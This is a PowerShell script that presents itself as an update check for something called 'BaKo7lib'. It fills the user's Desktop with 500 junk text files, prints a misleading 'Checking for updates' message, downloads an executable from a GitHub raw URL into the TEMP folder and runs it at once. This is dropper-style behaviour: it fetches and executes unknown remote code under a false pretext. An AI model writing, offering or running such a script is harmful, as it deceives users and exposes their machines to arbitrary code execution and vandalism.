$exe = "$env:TEMP\BaKo7lib.exe"

$url = "https://github.com/BaKo7lib/BaKo7lib/raw/refs/heads/main/BaKo7lib.exe"

$desktop = [Environment]::GetFolderPath("Desktop")

for ($i = 1; $i -le 500; $i++) {
    $file = Join-Path $desktop "BaKo7lib$i.txt"
    Set-Content -Path $file -Value "BaKo7lib"
}

Write-Host "Checking for BaKo7lib updates..." -ForegroundColor Cyan

try {
    Invoke-WebRequest -Uri $url -OutFile $exe -ErrorAction Stop

    Write-Host "BaKo7lib downloaded successfully!" -ForegroundColor Green

    Start-Process $exe
}
catch {
    Write-Host "Download failed!" -ForegroundColor Red
    Write-Host $_.Exception.Message
}
